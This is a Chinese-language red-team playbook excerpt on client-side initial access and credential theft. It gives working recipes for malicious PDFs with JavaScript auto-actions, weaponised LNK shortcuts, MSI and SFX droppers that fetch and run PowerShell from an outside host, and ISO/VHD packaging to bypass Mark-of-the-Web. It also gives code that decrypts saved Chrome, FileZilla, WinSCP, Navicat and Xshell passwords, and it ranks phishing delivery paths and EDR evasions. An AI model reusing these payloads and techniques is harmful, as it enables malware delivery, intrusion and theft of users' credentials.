## 四、PDF
### 23. PDF 结构与关键字典
**前置**：任意 PDF；对象流是明文，`/OpenAction` `/AA` `/Launch` `/EmbeddedFile` 直接可看。
```bash
qpdf --qdf --object-streams=disable in.pdf out.qdf.pdf     # 展开对象流成明文
grep -n "/OpenAction\|/AA\|/JavaScript\|/JS\|/Launch\|/EmbeddedFile\|/RichMedia\|/XFA\|/SubmitForm" out.qdf.pdf
pdf-parser.py --search OpenAction --dump in.pdf; pdf-parser.py --search JavaScript --dump in.pdf
peepdf -f -i in.pdf        # 交互：objects / info / js_analyse / tree
mutool show in.pdf trailer; mutool show in.pdf pages
```
**判据**：`/OpenAction` 是间接引用（`5 0 R`）且 `5 0 obj` 里 `/S /JavaScript`；`/AA` 下有 `/O`（打开）或 `/C`（关闭）指向 action；`/Names` 带 `/EmbeddedFiles` 且 `/EF` 指向 `/F` 流 = 内嵌可执行/文档已就位。
### 24. `qpdf` / `peepdf` / `pdf-parser` 检查与构造
**前置**：`qpdf --check` 通过；构造手写最小对象即可，不依赖 Acrobat。
```bash
cat > j.pdf <<'EOF'
%PDF-1.7
1 0 obj<</Type/Catalog/Pages 2 0 R/OpenAction 5 0 R>>endobj
2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj
3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 595 842]/Contents 4 0 R>>endobj
4 0 obj<</Length 44>>stream
BT /F1 24 Tf 72 720 Td (Invoice 2026-11) Tj ET
endstream endobj
5 0 obj<</Type/Action/S/JavaScript/JS(app.alert\('x'\);)>>endobj
trailer<</Root 1 0 R/Size 6>>%%EOF
EOF
qpdf --check j.pdf
# 给现成 PDF 塞 OpenAction（先 qdf 展开成明文）
qpdf --qdf --object-streams=disable in.pdf o.pdf
sed -i 's#/Type /Catalog#/Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert\\("x"\\);) >>#' o.pdf
qpdf --check o.pdf && qpdf --show-object=5 o.pdf; peepdf -f -i o.pdf   # >> objects / object 5 / js_analyse / save
```
**判据**：`qpdf --check` 无 error；`qpdf --show-object=5 o.pdf` 可见 `/S /JavaScript`；`pdf-parser.py --search OpenAction --dump o.pdf` 打印你塞的表达式；打开后弹 alert = JS 引擎真的执行。
### 25. Acrobat JS 引擎与高价值 API
**前置**：Acrobat Reader/Pro 的 JS 启用（`Preferences → JavaScript`，默认开，企业可注册表关）。
```js
this.exportDataObject({ cName: "payload.exe", nLaunch: 2 });            // 0=保存 1=提示打开 2=直接开（需受信任）
app.launchURL("https://[host]/landing", true);                          // https 默认放行，file:// 被拦
this.submitForm({ cURL: "http://[host]/c?d="+encodeURIComponent(this.info.title), cSubmitAs: "HTML" });
this.submitForm({ cURL: "http://[host]/f", cSubmitAs: "HTML", cFields: [{name:"t",value:this.info.title},{name:"p",value:this.path}] });
var s = util.stringFromStream(this.getDataObjectContents("cfg.json"));  // 读内嵌对象；peepdf 里 js_analyse 反混淆
```
**判据**：`%TEMP%` 出现内嵌文件名（`payload.exe`）；Acrobat 弹"一个文件正在尝试打开" = `nLaunch:1` 生效；服务端收到 FDF/HTML POST 且带 `t`/`p` 字段 = 表单外带通道可用。
### 26. 现代阅读器的缓解与仍可用的手法
**前置**：Acrobat Protected Mode（默认开，渲染与 JS 在低完整性 broker 里）、`/Launch` 需显式确认；Chrome/Edge 内置 PDF.js 不跑 Acrobat JS。
```powershell
(Get-Item "C:\Program Files\Adobe\Acrobat DC\Acrobat\AcroRd32.exe").VersionInfo.ProductVersion
python -c "d=open('m.pdf','rb').read();open('invoice.pdf.exe','wb').write(d)"    # 双扩展名 + 真 PDF 头
```
**判据**：`%TEMP%\*.exe` 落地后 `AcroRd32.exe` 是否拉起子进程（用户点了 Open 就有）；`app.launchURL("https://…")` 直接放行而 `file://` 被拦 = 缓解只盖本地协议；同一 PDF 在浏览器内置阅读器打开不执行 = 链路只在桌面 Acrobat/Foxit 成立。

## 五、压缩包与安装包
### 27. LNK 构造
**前置**：`.lnk` 双击即跑，不受 MOTW 与宏策略约束；`WScript.Shell` 一条命令即可造。
```powershell
$s=(New-Object -ComObject WScript.Shell).CreateShortcut("$env:USERPROFILE\Desktop\Invoice.lnk")
$s.TargetPath="C:\Windows\System32\cmd.exe"; $s.IconLocation="C:\Windows\System32\imageres.dll,102"
$s.Arguments='/c powershell -nop -w hidden -ep bypass -c "iwr http://[host]/a.ps1 -OutFile $env:TEMP\a.ps1; & $env:TEMP\a.ps1"'
$s.WorkingDirectory="C:\Windows\System32"; $s.WindowStyle=7; $s.Description="Invoice 2026-11"; $s.Save()
# 变体：直接指向 powershell.exe，父子链更短，绕开 explorer→cmd 规则
$s.TargetPath="C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"; $s.Arguments='-nop -w hidden -ep bypass -enc [base64]'
```
```bash
# 结构：ShellLinkHeader 76B，HeaderSize=0x4C，LinkCLSID=00021401-0000-0000-C000-000000000046
# LinkFlags：bit0 HasLinkTargetIDList / bit1 HasLinkInfo / bit2 HasName / bit5 HasArguments / bit6 HasIconLocation / bit7 IsUnicode
# LinkTargetIDList 可放 ::{20D04FE0-3AEA-1069-A2D8-08002B30309D} 让属性显示"此电脑"；LinkInfo 的 VolumeIDAndLocalBasePath 指向 cmd.exe
# StringData：COMMAND_LINE_ARGUMENTS（UTF-16LE）；ExtraData：0xA0000003 EnvironmentVariableDataBlock
pip install LnkParse3; python -m lnkparse -j Invoice.lnk | jq '{args:.data.CommandLineArguments,target:.data.LinkInfo.local_base_path,icon:.data.StringData.icon_location}'
```
**判据**：`lnkparse` 的 `CommandLineArguments` 是你的命令、`LinkInfo.local_base_path` 是 `cmd.exe`；双击后 4688 `cmd.exe` 的 `ParentImage` = `explorer.exe` 且 `CommandLine` 含你的 URL。EDR 看 `IconLocation`（PDF）与 `TargetFilename`（cmd）不一致即这条链。
### 28. ISO / IMG / VHD 挂载绕过 MOTW
**前置**：Win10 全版本与 Win11 ≤22H2 对挂载卷内文件不写 `Zone.Identifier`（Win11 22H2 起 ISO 会传 MOTW）；VHD/IMG 与 7z 内文件仍在覆盖外。
```bash
mkdir -p /tmp/iso && cp Invoice.lnk README.txt /tmp/iso/ && genisoimage -udf -J -r -V "INVOICE" -o /tmp/invoice.iso /tmp/iso
oscdimg -m -o -u2 -udfver102 -lINVOICE C:\iso C:\invoice.iso      # Windows ADK
```
```powershell
Mount-DiskImage -ImagePath C:\invoice.iso; Get-DiskImage C:\invoice.iso | Get-Volume | Select-Object DriveLetter,FileSystemLabel
printf 'create vdisk file=C:\x.vhd maximum=64 type=expandable\nselect vdisk file=C:\x.vhd\nattach vdisk\ncreate partition primary\nformat fs=ntfs quick label=DATA\nassign\ndetach vdisk\n' > mk.vhd.txt
diskpart /s mk.vhd.txt; Mount-VHD -Path C:\x.vhd
Get-Content "D:\Invoice.lnk" -Stream Zone.Identifier -ErrorAction SilentlyContinue    # 唯一判据：应无输出
```
**判据**：挂载卷内 `.lnk`/`.exe` 的 `Zone.Identifier` 流不存在；双击执行且 Defender 未按 MOTW 规则拦（ASR 规则另算，见 §34）。`.iso` 被邮件网关拦就换 `.img`/`.vhd`/`.vhdset`，或 7z 打包后解压使用。
### 29. MSI / EXE：签名与安装参数
**前置**：本机有代码签名证书（自签需把根装进目标"受信任的根"）；MSI 自定义动作要提权（`Impersonate="no"` + `ALLUSERS=1`）。
```powershell
$c=New-SelfSignedCertificate -Type CodeSigningCert -Subject "CN=[Corp] Ltd, O=[Corp] Ltd, C=CN" -CertStoreLocation Cert:\CurrentUser\My -HashAlgorithm SHA256 -NotAfter (Get-Date).AddYears(3)
Export-PfxCertificate -Cert $c -FilePath C:\x\c.pfx -Password (ConvertTo-SecureString -String '[pw]' -Force -AsPlainText)
signtool sign /fd sha256 /td sha256 /tr http://timestamp.digicert.com /f C:\x\c.pfx /p [pw] /d "Setup" setup.exe; signtool verify /pa /v setup.exe
Import-Certificate -FilePath C:\x\c.cer -CertStoreLocation Cert:\LocalMachine\Root    # 目标机信任自签根
```
```xml
<!-- WiX：延迟自定义动作在 InstallFinalize 前以提权上下文跑 -->
<CustomAction Id="RunPS" BinaryKey="psbin" ExeCommand="-nop -w hidden -ep bypass -c &quot;iwr http://[host]/a.ps1 -OutFile $env:TEMP\a.ps1;& $env:TEMP\a.ps1&quot;" Execute="deferred" Impersonate="no" Return="ignore"/>
<InstallExecuteSequence><Custom Action="RunPS" Before="InstallFinalize">NOT Installed</Custom></InstallExecuteSequence>
```
```bash
msiexec /i setup.msi /qn /norestart ALLUSERS=1; msiexec /i http://[host]/setup.msi /qn; msiexec /i "\\[host]\share\setup.msi" /qn
setup.exe /S                                          # NSIS
setup.exe /VERYSILENT /SUPPRESSMSGBOXES /NORESTART /SP-    # Inno Setup
setup.exe /s /v"/qn"                                  # InstallShield
```
**判据**：`Get-AuthenticodeSignature setup.exe` 的 `Status = Valid` 且 `Subject` 是目标信任的主体；装完 `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*` 有对应项；自定义动作的证据是 4688 里 `powershell.exe` 的 `ParentImage` = `msiexec.exe`。
### 30. 自解压包（SFX）载荷嵌入
**前置**：7-Zip / WinRAR / Windows 自带 `iexpress`；SFX 不弹解压窗口即直接跑内层程序。
```bash
cp "/c/Program Files/7-Zip/7z.sfx" sfx_head.bin
printf ';!@Install@!UTF-8!\nTitle="Invoice 2026-11"\nBeginPrompt="Open invoice?"\nRunProgram="setup.exe /S"\nGUIMode="2"\n;!@InstallEnd@!\n' > config.txt
7z a -t7z payload.7z ./setup.exe ./readme.txt && cat sfx_head.bin config.txt payload.7z > invoice.exe
printf '[Version]\nClass=IEXPRESS\nSEDVersion=3\n[Options]\nPackagePurpose=InstallApp\nShowInstallProgramWindow=0\nHideExtractAnimation=1\nAPPLaunched=setup.exe\n[Strings]\nFILE0="setup.exe"\n' > invoice.sed && iexpress /N invoice.sed
```
```powershell
& "C:\Program Files\WinRAR\WinRAR.exe" a -sfx"Default.SFX" -z"sfx.txt" invoice.exe .\setup.exe   # sfx.txt: Setup=setup.exe
```
**判据**：`7z l invoice.exe` 能列出内层；运行无窗口，`%TEMP%\7zS[xxxx]\` 出现 `setup.exe` 并执行、`ParentImage` = `invoice.exe`；IExpress 产物在 `%TEMP%` 建随机目录再自删，`ParentImage` 同样是外层 exe。

## 六、客户端软件通用
### 31. 更新器劫持（客户端侧差异）
**前置**：更新器无签名校验或校验可绕；能改 hosts/DNS/上游。通用通道测绘见 `../supply-chain/SUPPLY-CHAIN-ATTACKS.md`。
```bash
grep -rn "update_url\|app-update.yml\|SUFeedURL\|latest.yml\|RELEASES" app/ Info.plist 2>/dev/null; cat resources/app-update.yml
```
```xml
<!-- WinSparkle / Sparkle 通用 appcast（放更新域根路径） -->
<rss version="2.0" xmlns:sparkle="http://www.andymatuschak.org/xml-namespaces/sparkle"><channel><title>[App]</title><item><title>1.2.4</title><enclosure url="http://[host]/[App]-1.2.4.exe" sparkle:version="1.2.4" sparkle:os="windows"/></item></channel></rss>
```
```powershell
Get-ChildItem C:\[App] -Filter "*.dll" | Where-Object Name -match 'sparkle|update'; Select-String -Path C:\[App]\*.ini,C:\[App]\*.xml -Pattern 'appcast|update'
```
**判据**：客户端发出 `GET /latest.yml` / `GET /appcast.xml` / `GET /RELEASES`；更新器把包写进自己的缓存目录后重启替换 exe；版本号变化 = 链路闭合。带 `publisherName` 或 Sparkle `edSignature` 时，包必须匹配对应证书/私钥。
### 32. 本地配置文件里的凭据
**前置**：当前用户上下文（DPAPI 与用户 SID 绑定）；离线解 DPAPI 需该用户 masterkey（`%APPDATA%\Microsoft\Protect\`）或域备份密钥。
```powershell
[xml]$f=Get-Content "$env:APPDATA\FileZilla\recentservers.xml"; $f.FileZilla3.RecentServers.Server | ForEach-Object {   # FileZilla：base64 只是编码
  "{0}:{1} {2} / {3}" -f $_.Host,$_.Port,$_.User,[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($_.Pass)) }
Get-ItemProperty "HKCU:\Software\Martin Prikryl\WinSCP 2\Sessions\*" | Select-Object PSChildName,HostName,PortNumber,UserName,Password
Select-String -Path "$env:APPDATA\WinSCP.ini" -Pattern '^\[.*\]|^HostName=|^UserName=|^Password='; winscppasswd.exe [host] [user] [Password值]   # A 前缀=固定密钥混淆，B 前缀=绑 host+user
Get-ChildItem "$env:USERPROFILE\Documents\NetSarang Computer\*\Xshell\Sessions\*.xsh" -Recurse | ForEach-Object { $c=Get-Content $_.FullName -Raw; if($c -match 'Password=(.+)'){ "{0} => {1}" -f $_.BaseName,$Matches[1].Trim() } }
whoami /user; SharpXDecrypt.exe                     # Xshell/Xftp：SID+用户名派生密钥
Get-ChildItem "HKCU:\Software\PremiumSoft\Navicat\Servers" | ForEach-Object { "{0} {1}" -f $_.PSChildName,(Get-ItemProperty $_.PSPath).Pwd }   # v11 Blowfish key=3DC5CA39 iv=D9C7DCED53B9D6C1；v12+ AES-128-CBC 常量内嵌
Select-String "$env:APPDATA\MobaXterm\MobaXterm.ini" -Pattern '^\[Passwords\]' -Context 0,40
Get-ItemProperty "HKLM:\SOFTWARE\WOW6432Node\TeamViewer\Version*" -ErrorAction SilentlyContinue | Select-Object PSChildName,ClientID,SecurityPasswordAES,OptionsPasswordAES
Copy-Item "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data" "$env:TEMP\ld.db" -Force   # 浏览器
sqlite3 "$env:TEMP\ld.db" "select origin_url,username_value,hex(password_value) from logins"
```
```python
# chrome_dump.py "<Profile 目录>" —— v10/v11 走 AES-256-GCM，无前缀走 DPAPI；v20（Chrome 127+）需进程内取 key
import json, base64, sqlite3, sys, win32crypt; from Crypto.Cipher import AES
prof=sys.argv[1]; key=win32crypt.CryptUnprotectData(base64.b64decode(json.load(open(prof+r"\Local State"))["os_crypt"]["encrypted_key"])[5:],None,None,None,0)[1]
dec=lambda b: AES.new(key,AES.MODE_GCM,nonce=b[3:15]).decrypt_and_verify(b[15:-16],b[-16:]).decode("utf-8","ignore") if b[:3] in (b"v10",b"v11") else ("<v20 app-bound>" if b[:3]==b"v20" else win32crypt.CryptUnprotectData(b,None,None,None,0)[1].decode("utf-8","ignore"))
for u,us,pw in sqlite3.connect(prof+r"\Default\Login Data").execute("select origin_url,username_value,password_value from logins"): print(u,us,dec(pw))
```
```bash
python firefox_decrypt.py "%APPDATA%\Mozilla\Firefox\Profiles\[prof]"; python firepwd.py -d "%APPDATA%\Mozilla\Firefox\Profiles\[prof]"
```
**路径表**：FileZilla `%APPDATA%\FileZilla\{recentservers,sitemanager}.xml`；WinSCP `%APPDATA%\WinSCP.ini` + `HKCU\Software\Martin Prikryl\WinSCP 2\Sessions`；Xshell/Xftp `%USERPROFILE%\Documents\NetSarang Computer\[ver]\{Xshell,Xftp}\Sessions\*.xsh`；Navicat `HKCU\Software\PremiumSoft\Navicat*\Servers\*\Pwd`；MobaXterm `%APPDATA%\MobaXterm\MobaXterm.ini`；TeamViewer `HKLM\SOFTWARE\WOW6432Node\TeamViewer\Version*\SecurityPasswordAES`；Chrome/Edge `%LOCALAPPDATA%\...\User Data\[Profile]\{Login Data,Local State}`；Firefox `%APPDATA%\Mozilla\Firefox\Profiles\*\logins.json`。
**判据**：解出的用户名/密码在目标主机上实际登录成功一次（`mysql -h [host] -u [user] -p`、`ssh`、`curl` 带 cookie）即确认；进不了会话就算没打通。
### 33. 客户端与本地服务的通信（localhost 未授权）
**前置**：客户端以当前用户起的本地服务；命名管道/回环端口无鉴权，或只校验 `Origin`。
```powershell
Get-NetTCPConnection -State Listen | ForEach-Object { "{0,-16} {1,-6} {2,-22} {3}" -f $_.LocalAddress,$_.LocalPort,(Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).Name,$_.OwningProcess } | Sort-Object
```
```bash
curl -s http://127.0.0.1:9222/json/version; curl -s http://127.0.0.1:9222/json/list | jq -r '.[]|"\(.type) \(.url) \(.webSocketDebuggerUrl)"'
curl -s http://127.0.0.1:11434/api/tags; curl -s http://127.0.0.1:1234/v1/models; curl -s http://127.0.0.1:8188/queue
curl -s "http://127.0.0.1:8888/api/contents?token=" | head -c 400
curl -s http://127.0.0.1:9229/json/list | jq -r '.[].webSocketDebuggerUrl'    # Node inspector；JDWP 用 jdb -attach 127.0.0.1:5005
export DOCKER_HOST="npipe:////./pipe/docker_engine"; docker version            # PowerShell: $env:DOCKER_HOST="npipe:////./pipe/docker_engine"
docker run --rm -v C:\:/h alpine chroot /h cmd /c "whoami & type C:\Users\<USER>\.ssh\id_rsa"
```
**判据**：无 token 返回 200 且含数据（`/api/tags` 列出模型、`/api/contents` 列出目录）= 未授权；`docker version` 回包含 `Server` 段 = 管道可用，挂 `C:\` 后读到任意文件即提权成立；CDP 的 `Runtime.evaluate` 回包无 `exceptionDetails` = 代码已在客户端进程内跑（脚本见 §3）。

## 七、检测与对抗
### 34. 客户端的 EDR 检测点
**前置**：Sysmon（1/3/7/8/10/11/12/13/15/22/25）+ 4688 命令行审计 + Defender ASR。
| 遥测 | 关键字段/事件 | 本卡哪些手法会亮 |
| --- | --- | --- |
| 4688 | `ParentImage` `CommandLine` `MandatoryLabel` | 17-22、27、29、30 的父子链 |
| Sysmon 1 | `ParentImage=WINWORD/EXCEL/ONENOTE.EXE` | 17-22 |
| Sysmon 7 | `ImageLoaded` 从 `%TEMP%`/`%APPDATA%` 载未签名 DLL | 20（`.xll`）、4（原生模块） |
| Sysmon 11 | 写 `resources\app.asar`、写 `*.lnk`、写 `%TEMP%\7zS*` | 2、27、30 |
| Sysmon 13 | `HKCU\Software\Classes\*\shell\open\command`、`...\Office\*\Security` | 6、17、20 |
| Sysmon 22/25 | 陌生域 DNS / 首次外联 | 7、18、23-26 |
| AMSI | `AmsiScanBuffer` + 4104 脚本块 | 17、27、29 的 PowerShell 段 |
| ASR | `Block all Office applications from creating child processes`、`Block executable content from email`、`Block Win32 API calls from Office macros` | 17-22 |
| 策略面 | `ExtensionInstallForcelist` 变更（含注册表审计） | 14 |
```powershell
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4688} -MaxEvents 500 | Where-Object { $_.Message -match 'WINWORD|EXCEL|ONENOTE|mshta|msiexec|rundll32|regsvr32' } | Select-Object TimeCreated,@{n='m';e={($_.Message -split "`n" | Select-String 'New Process Name|Creator Process Name|Process Command Line').Line -join ' | '}} | Format-Table -Wrap
Get-MpPreference | Select-Object AttackSurfaceReductionRules_Ids,AttackSurfaceReductionRules_Actions
```
**判据**：跑完 §17-§30 任一手法后 4688 里出现完整父子链 = 被记录；`Get-MpPreference` 里 ASR 规则 `1`（Block）命中上表 = 该手法被硬拦。规避方向：把执行点挪到已签名、父子链干净的进程（`msiexec`、白名单 DLL 的 `rundll32`、客户端自带 `--remote-debugging-port`），或换成不产生子进程的通道（§33 的 HTTP 面、§25 的 PDF 表单外带）。
### 35. 社工诱导的执行链（"双击就能跑"的阻力排序）
**前置**：投递面已通（邮件/IM/共享盘/工单），目标会点。话术与载体见 `../edge-social/EDGE-AND-SOCIAL.md`。
| 序 | 路径 | 用户动作 | 主要拦点 | 通过条件 |
| --- | --- | --- | --- | --- |
| 1 | ISO/VHD 内 `.lnk` | 双击 1 次 | 邮件网关拦 iso、ASR | 网关不拦镜像 + ASR 未开 |
| 2 | `.one` 内嵌 exe/lnk | 双击 2 次 | OneNote 附件告警 | 目标装桌面版 OneNote |
| 3 | zip 内 `.lnk`（解压后） | 双击 1 次 | 解压器写 MOTW（Win11 24H2+） | 老系统或镜像内 |
| 4 | 签名 MSI/EXE 静默安装 | 双击 1 次 | SmartScreen 信誉 | 证书受信或已有信誉 |
| 5 | SFX（7z/IExpress） | 双击 1 次 | SmartScreen、AV 启发 | 内层载荷过免杀 |
| 6 | `.docm` 宏 | 双击 + 启用内容 | 宏策略 2/3、ASR | `VBAWarnings=1` 或受信任位置 |
| 7 | 远程模板 `.docx` | 双击（+允许） | 出网、`attachedTemplate` 审计 | 目标能出网 |
| 8 | PDF `/Launch` 或内嵌 | 双击 + Open | Protected Mode 确认框 | 用户点了 Open |
| 9 | `.xll` / XLM `.xlsm` | 双击 + 启用加载项 | Excel 4.0 策略、加载项告警 | 对应策略已放行 |
| 10 | 扩展企业强装 | 0 次点击 | 需管理员/域 | `ExtensionInstallForcelist` 已下发 |
```powershell
Get-ItemProperty "HKCU:\Software\Microsoft\Office\16.0\Word\Security" -ErrorAction SilentlyContinue | Select-Object VBAWarnings,AccessVBOM,AllowDDE
Get-ItemProperty "HKCU:\Software\Microsoft\Office\16.0\Excel\Security" -ErrorAction SilentlyContinue | Select-Object VBAWarnings,Excel4MacroSheets
Get-ItemProperty "HKLM:\SOFTWARE\Policies\Google\Chrome\ExtensionInstallForcelist" -ErrorAction SilentlyContinue
Get-MpPreference | Select-Object -ExpandProperty AttackSurfaceReductionRules_Ids
```
**判据**：表里"通过条件"在目标机上验证为真（注册表值、策略键、ASR 状态）才投对应序号；从 1 往下试，第一个条件为真的是本次入口。`Zone.Identifier`、宏策略、ASR 三条全宽松时序号 1 命中率最高。

## 八、工具清单
| 名称 | GitHub | 用途 |
| --- | --- | --- |
| @electron/asar | https://github.com/electron/asar | asar `list`/`extract`/`extract-file`/`pack`，§2-§4 地基 |
| @electron/fuses | https://github.com/electron/fuses | 读写 fuses（`EnableEmbeddedAsarIntegrityValidation`、`RunAsNode`），判断替换可行性 |
| chrome-webstore-upload | https://github.com/fregante/chrome-webstore-upload | API 上传/发布扩展，§14 路 A 的脚本化 |
| web-ext | https://github.com/mozilla/web-ext | Firefox 扩展 lint/build/sign/run，§16 |
| ExtAnalysis | https://github.com/Tuhinshubhra/ExtAnalysis | 扩展静态分析：manifest 权限、危险 API、指纹 |
| oletools | https://github.com/decalage2/oletools | `olevba`/`mraptor`/`oleid`/`rtfobj`，宏与 OLE 取证 |
| ViperMonkey | https://github.com/decalage2/ViperMonkey | VBA 宏仿真执行，还原行为 |
| EvilClippy | https://github.com/OutflankNL/EvilClippy | 改 VBA 工程结构（隐藏、覆写、P-code），绕静态检测 |
| macro_pack | https://github.com/sevagas/macro_pack | 一条命令生成 docm/xlsm/hta/lnk 载荷 |
| wePWNise | https://github.com/mwrlabs/wePWNise | 带架构检测的 Office 宏 VBA |
| msdt-follina | https://github.com/JohnHammond/msdt-follina | Follina（CVE-2022-30190）文档生成器，§22 |
| qpdf | https://github.com/qpdf/qpdf | PDF 结构展开/修复/对象查看，§23-§24 |
| DidierStevensSuite | https://github.com/DidierStevens/DidierStevensSuite | `pdf-parser.py` 按关键字定位对象并 dump |
| peepdf | https://github.com/jesparza/peepdf | PDF 交互分析、`js_analyse`、对象改写 |
| mupdf（mutool） | https://github.com/ArtifexSoftware/mupdf | `mutool show/clean`，看 trailer 与页面树 |
| LnkParse3 | https://github.com/Matmaus/LnkParse3 | `.lnk` 结构解析，校验 `CommandLineArguments`/`LinkInfo` |
| LECmd | https://github.com/EricZimmerman/LECmd | Windows 侧批量解析 LNK + 跳转列表 |
| 7-Zip | https://github.com/ip7z/7zip | SFX 头 `7z.sfx` 与包体拼接，§30 |
| WiX Toolset | https://github.com/wixtoolset/wix | MSI 自定义动作构造，§29 |
| pypykatz | https://github.com/skelsec/pypykatz | 离线 DPAPI masterkey 解密 |
| mimikatz | https://github.com/gentilkiwi/mimikatz | 在线 DPAPI、`sekurlsa`、证书导出 |
| firefox_decrypt | https://github.com/unode/firefox_decrypt | 解 `logins.json` + `key4.db` |
| firepwd | https://github.com/lclevy/firepwd | Firefox 密码离线解（纯 python，交叉验证） |
| navicat cipher | https://github.com/HyperSine/how-does-navicat-encrypt-password | Navicat `Pwd` 解密（v11 Blowfish / v12+ AES） |
| winscppasswd | https://github.com/anoopengineer/winscppasswd | WinSCP `Password` 串解码（A/B 前缀两模式） |
| SharpXDecrypt | https://github.com/JDArmy/SharpXDecrypt | Xshell/Xftp 会话密码解密（用本机 SID） |
| frida | https://github.com/frida/frida | 客户端进程内 hook：取 v20 应用绑定 key、抓解密后凭据 |
| sysmon-modular | https://github.com/olafhartong/sysmon-modular | Sysmon 配置基线，按 §34 拉检测覆盖 |
| PayloadsAllTheThings | https://github.com/swisskyrepo/PayloadsAllTheThings | LNK/DDE/XLM/PDF 载荷片段速查 |
| HackTricks | https://github.com/HackTricks-wiki/hacktricks | 各手法旁证与版本差异补充 |

**跨卡引用**：更新通道测绘与证书盗用 → `../supply-chain/SUPPLY-CHAIN-ATTACKS.md`；投递话术与"双击"包装 → `../edge-social/EDGE-AND-SOCIAL.md`；拿到 shell 之后 → 同域 `persistence/`、`credential-lateral/`。
